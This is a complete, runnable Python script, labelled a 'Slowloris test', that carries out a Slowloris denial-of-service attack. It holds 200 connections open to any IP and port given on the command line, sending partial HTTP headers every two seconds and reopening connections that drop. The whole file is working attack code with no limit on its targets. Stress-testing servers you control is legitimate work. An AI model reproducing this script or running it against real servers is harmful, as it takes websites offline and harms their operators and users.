import socket
import time
import random
import sys

def init_socket(ip, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4)
    s.connect((ip, port))
    s.send("GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode("utf-8"))
    s.send("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n".encode("utf-8"))
    s.send("Accept-language: en-US,en,q=0.5\r\n".encode("utf-8"))
    return s

def main():
    if len(sys.argv) != 3:
        print("Usage: python3 slowloris_test.py <ip> <port>")
        sys.exit(1)
        
    ip = sys.argv[1]
    port = int(sys.argv[2])
    socket_count = 200
    
    print(f"Starting Slowloris test on {ip}:{port} with {socket_count} sockets")
    sockets = []
    
    for _ in range(socket_count):
        try:
            s = init_socket(ip, port)
            sockets.append(s)
        except Exception as e:
            break
            
    print(f"Successfully opened {len(sockets)} connections.")
    
    while True:
        try:
            print(f"Sending keep-alive headers to {len(sockets)} sockets...")
            for s in list(sockets):
                try:
                    s.send("X-a: {}\r\n".format(random.randint(1, 5000)).encode("utf-8"))
                except socket.error:
                    sockets.remove(s)
            
            # Recreate dead sockets
            for _ in range(socket_count - len(sockets)):
                try:
                    s = init_socket(ip, port)
                    sockets.append(s)
                except Exception as e:
                    break
                    
            time.sleep(2) # Send partial header every 2 seconds
        except KeyboardInterrupt:
            print("\nStopping...")
            break

if __name__ == "__main__":
    main()
